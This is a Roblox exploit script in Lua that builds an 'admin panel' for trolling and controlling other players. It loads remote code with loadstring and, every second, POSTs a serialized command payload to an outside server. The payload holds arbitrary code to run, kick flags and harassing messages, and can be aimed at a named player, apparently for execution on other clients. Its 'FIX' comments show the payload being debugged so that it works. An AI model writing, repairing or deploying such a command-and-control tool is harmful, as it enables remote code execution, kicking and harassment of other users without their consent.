local UseTarget = false                              -- FIX: was true, blocked everything by default
getgenv().target = "Everyone"                        -- FIX: initialized so payload isn't a no-op
getgenv().RunCodeOn = false
getgenv().RunCodeCode = [[ print("dumbass no code") ]]
getgenv().SendMessage = false
getgenv().SendMessageMessage = "You have been clapped"
getgenv().KickMessage = "clapped"
getgenv().KickPlayer = false

local Library = loadstring(game:HttpGet("https://raw.githubusercontent.com/RuinWare/RuinUI/refs/heads/main/Library.lua"))()

local window = Library:CreateWindow({
    name = "ruinware admin panel bullshit",
    subtitle = "panel | v1.0",
})

local tab = window:CreateTab({ name = "stuff", })

tab:CreateLeftRow()
tab:CreateSection({ name = "trolls", })

tab:CreateInput({
    name = "target",
    value = "Everyone",
    callback = function(text)
        getgenv().target = text
        if text == "Everyone" or text == "everyone" then   -- FIX: was `or "everyone"` (always truthy)
            UseTarget = false
        else
            UseTarget = true
        end
    end,
})

tab:CreateButton({
    name = "Run custom code",
    callback = function()
        getgenv().RunCodeOn = true
        task.wait(1)
        getgenv().RunCodeOn = false
    end,
})

tab:CreateInput({
    name = "code:",
    value = "",
    callback = function(text)
        getgenv().RunCodeCode = text                       -- FIX: store string, don't run it
    end,
})

tab:CreateButton({
    name = "send message",
    callback = function()
        getgenv().SendMessage = true
        task.wait(1)
        getgenv().SendMessage = false
    end,
})

tab:CreateInput({
    name = "message:",
    value = "You have been clapped",
    callback = function(text)
        getgenv().SendMessageMessage = text
    end,
})

tab:CreateRightRow()
tab:CreateSection({ name = "Useful", })

tab:CreateButton({
    name = "kick user",
    callback = function()
        getgenv().KickPlayer = true
        task.wait(1)
        getgenv().KickPlayer = false
    end,
})

tab:CreateInput({
    name = "message:",
    value = "clapped",
    callback = function(text)
        getgenv().KickMessage = text
    end,
})

-- ============================================================
-- Payload serialization + sender
-- ============================================================
local RunService = game:GetService("RunService")

local function serialize(v)
    local t = type(v)
    if t == "string" then return string.format("%q", v)
    elseif t == "number" or t == "boolean" then return tostring(v)
    elseif t == "nil" then return "nil"
    elseif t == "table" then
        local parts = {}
        for k, val in pairs(v) do
            parts[#parts + 1] = "[" .. serialize(k) .. "]=" .. serialize(val)
        end
        return "{" .. table.concat(parts, ",") .. "}"
    else
        return string.format("%q", tostring(v))
    end
end

local function buildPayload()
    local assigns = string.format([=[
getgenv().RUNCCODE = %s
getgenv().CCODE = %s
getgenv().KICKTHEPLAYER = %s
getgenv().TROLLMESSAGE = %s
getgenv().MESSAGETEXTMESSAGESEND = %s
getgenv().SENDMESSAGES = %s
]=],
        serialize(getgenv().RunCodeOn),
        serialize(getgenv().RunCodeCode),
        serialize(getgenv().KickPlayer),
        serialize(getgenv().KickMessage),
        serialize(getgenv().SendMessageMessage),
        serialize(getgenv().SendMessage)
    )

    if UseTarget == true then
        return string.format([=[
if game.Players.LocalPlayer.Name == %s then
%s
end
]=], serialize(getgenv().target), assigns)
    else
        return assigns
    end
end

-- latest payload, refreshed every frame
local currentPayload = buildPayload()
RunService.Heartbeat:Connect(function()
    currentPayload = buildPayload()
end)

-- send whatever the latest payload is, every second
while true do
    local ok, err = pcall(function()                       -- FIX: log errors so failures aren't silent
        http_request({
            Url = "https://dddddskwkswmwmsks.up.railway.app/",
            Method = "POST",
            Headers = { ["Content-Type"] = "text/plain" },
            Body = currentPayload,
        })
    end)
    if not ok then
        warn("[master] http_request failed:", err)
    end
    task.wait(1)
end
